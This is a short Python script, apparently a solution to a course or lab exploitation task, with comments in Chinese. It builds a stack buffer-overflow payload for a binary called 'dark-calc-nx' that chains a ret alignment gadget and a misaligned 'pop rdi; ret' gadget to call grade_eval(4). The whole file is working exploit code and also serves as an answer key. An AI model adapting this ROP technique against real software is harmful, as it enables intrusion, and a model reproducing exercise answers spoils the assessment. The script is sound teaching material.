#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx"""

import struct
import sys

# 栈不可执行，只能在 .text 里找现成的 gadget，题目提示的区间是 0x4019d0 ~ 0x401ae3
# __libc_csu_init 末尾的 41 5f c3（pop r15; ret），从中间错一位读就是 5f c3 = pop rdi; ret
pop_rdi  = 0x401a33        # 5f c3      pop rdi ; ret
ret_only = 0x401a34        # c3         ret
grade    = 0x401978        # grade_eval

payload  = b"A" * 16                              # expression[16]
payload += b"B" * 8                               # saved rbp，后面用不到
payload += struct.pack("<Q", ret_only)            # 先空转一个 ret，把 rsp 调成 16 字节对齐
payload += struct.pack("<Q", pop_rdi)             # pop rdi ; ret
payload += struct.pack("<Q", 4)                   # rdi = 4
payload += struct.pack("<Q", grade)               # grade_eval(4)

sys.stdout.buffer.write(payload)
